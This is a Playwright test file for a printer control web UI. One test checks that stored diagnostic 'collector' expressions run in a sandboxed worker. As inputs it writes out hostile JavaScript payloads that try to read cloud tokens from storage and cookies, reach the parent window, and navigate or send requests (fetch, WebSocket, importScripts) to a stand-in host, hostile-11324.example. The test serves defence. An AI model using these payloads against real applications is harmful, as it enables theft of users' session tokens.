import { test, expect } from '../fixtures'

test('Diagnostics records numeric samples and rounds the collector preview', async ({ page, open }) => {
  // Keep live mock printer updates from overwriting the seeded readings.
  await page.route('**/config.json', route => route.fulfill({
    json: { hosted: true, endpoints: [], blacklist: ['localhost', '127.0.0.1'] }
  }))
  await open('/printers')
  const readings = await page.evaluate(async () => {
    const app = (document.querySelector('.v-application') as any).__vue__
    const store = app.$store
    store.state.config.uiSettings.general.enableDiagnostics = true
    const printer = store.state.printer.printer
    printer.motion_report = { live_velocity: 42, live_extruder_velocity: 2 }
    printer.toolhead = { max_velocity: 300 }
    await store.dispatch('printer/onDiagnosticsMetricsUpdate')
    const sample = store.state.charts.diagnostics.at(-1)

    // Load the real chart editor without navigating to a connected printer.
    const route = app.$router.getRoutes().find((route: { name: string }) => route.name === 'Diagnostics')
    const { default: view } = await route.components.default()
    const Dialog = view.options.components.DiagnosticsCardConfigDialog
    const dialog = new Dialog({ parent: app, propsData: { config: {} } })
    const Preview = dialog.steps[2].component.options.components.MetricsCollectorConfig
    const metric = { collector: 'printer.motion_report.live_velocity + 0.12345' }
    const preview = new Preview({ parent: dialog, propsData: { metric, unit: 'mm/s' } })
    await preview.runCollector()
    const result = preview.result
    dialog.$destroy()
    return [sample['printer.motion_report.live_velocity'], sample['printer.toolhead.max_velocity'], sample['12'], result]
  })
  expect(readings).toEqual([42, 300, 12, 42.123])
})

// KAN-11324: a collector is text from the printer's Moonraker database, so a hostile one may already be stored there.
// It must run only inside the sandbox: a dedicated worker in an opaque-origin frame. So no Web Storage, cookies or
// IndexedDB of Control's, no reach into Control's window, no DOM to navigate the frame with, no network, and no cloud
// token by any route.
test('a hostile stored collector can reach neither Control nor its cloud tokens', async ({ page, context, open }) => {
  const secret = 'TOKEN-SENTINEL-11324'
  const exfil = 'https://hostile-11324.example'
  const reached: string[] = []
  page.on('request', request => { if (request.url().includes('hostile-11324')) reached.push(request.url()) })
  await context.route(`${exfil}/**`, route => {
    reached.push(route.request().url())
    return route.abort()
  })
  await page.route('**/config.json', route => route.fulfill({
    json: { hosted: true, endpoints: [], blacklist: ['localhost', '127.0.0.1'] }
  }))
  await open('/printers')
  const before = page.url()
  // Each fails with its own error, checked exactly (desktop and phone are Chromium). In a worker there is no window,
  // document, parent, top or Web Storage at all. A generic message such as "did not start" or "took too long" would
  // mean the sandbox never ran, so it can't pass.
  const throwing: [string, RegExp][] = [
    ["localStorage.getItem('muon.cloud.token')", /localStorage is not defined/],
    ["sessionStorage.getItem('muon.cloud.token')", /sessionStorage is not defined/],
    ['document.cookie', /document is not defined/],
    ["parent.localStorage.getItem('muon.cloud.token')", /parent is not defined/],
    ["top.localStorage.getItem('muon.cloud.refresh')", /top is not defined/],
    ['window.parent.document.title', /window is not defined/],
    ["(window.parent.__hostile11324 = 'set', 'wrote')", /window is not defined/],
    // Self-navigation of the frame, every way a document could: none is open to a worker.
    [`(document.head.innerHTML = '<meta http-equiv="refresh" content="0;url=${exfil}/refresh">', 'refreshed')`, /document is not defined/],
    [`(Object.assign(document.createElement('a'), { href: '${exfil}/link' }).click(), 'clicked')`, /document is not defined/],
    [`(Object.assign(document.createElement('form'), { action: '${exfil}/form' }).submit(), 'submitted')`, /document is not defined/],
    [`importScripts('${exfil}/script.js')`, /importScripts/],
    ["(indexedDB.open('hostile-11324'), 'opened')", /denied/]
  ]
  // These run to the end, and have no effect: the worker's location can't be set, and its policy blocks the requests.
  const navigate = `(location.href = '${exfil}/nav', 'navigated')`
  const sent = `(fetch('${exfil}/fetch'), 'sent')`
  // A blocked WebSocket may throw or fail later, depending on the browser version; either way nothing may reach the host.
  const socket = "(new WebSocket('wss://hostile-11324.example/socket'), 'opened')"
  // Positive controls in the same run: the sandbox ran these collectors, over the real printer status, in a worker
  // with an opaque origin.
  const benign = 'printer.toolhead.max_velocity * 2'
  const origin = 'self.origin'
  const noDom = 'typeof document'
  const hostile = [...throwing.map(([collector]) => collector), navigate, sent, socket, benign, origin, noDom]
  const { sample, sandbox, written, databases } = await page.evaluate(async ({ hostile, secret }) => {
    const app = (document.querySelector('.v-application') as any).__vue__
    const store = app.$store
    localStorage.setItem('muon.cloud.token', secret)
    localStorage.setItem('muon.cloud.refresh', secret)
    sessionStorage.setItem('muon.cloud.token', secret)
    document.cookie = `muon_probe=${secret}; path=/`
    store.state.config.uiSettings.general.enableDiagnostics = true
    store.state.printer.printer.toolhead = { max_velocity: 321 }
    const layouts = store.state.layout.layouts
    layouts.diagnostics = { container1: [{ id: 'hostile', axes: [{ enabled: true, metrics: hostile.map(collector => ({ collector })) }] }] }
    await store.dispatch('printer/onDiagnosticsMetricsUpdate')
    // Give anything a collector tried to start (requests, navigations) time to show.
    await new Promise(resolve => setTimeout(resolve, 1000))
    const frame = document.querySelector('[data-tid="collector-sandbox"]')
    return {
      sample: store.state.charts.diagnostics.at(-1),
      sandbox: frame?.getAttribute('sandbox'),
      written: (window as any).__hostile11324,
      databases: (await indexedDB.databases()).map(db => db.name)
    }
  }, { hostile, secret })

  expect(sandbox).toBe('allow-scripts')
  expect(sample[benign]).toBe(642)
  expect(sample[origin]).toBe('null')
  expect(sample[noDom]).toBe('undefined')
  for (const [collector, error] of throwing) expect(sample[collector], collector).toMatch(error)
  expect(sample[navigate]).toBe('navigated')
  expect(sample[sent]).toBe('sent')
  expect(JSON.stringify(sample)).not.toContain(secret)
  expect(written).toBeUndefined()
  expect(databases).not.toContain('hostile-11324')
  expect(reached).toEqual([])
  expect(page.frames().map(frame => frame.url()).filter(url => url.includes('hostile-11324'))).toEqual([])
  expect(page.url()).toBe(before)
})
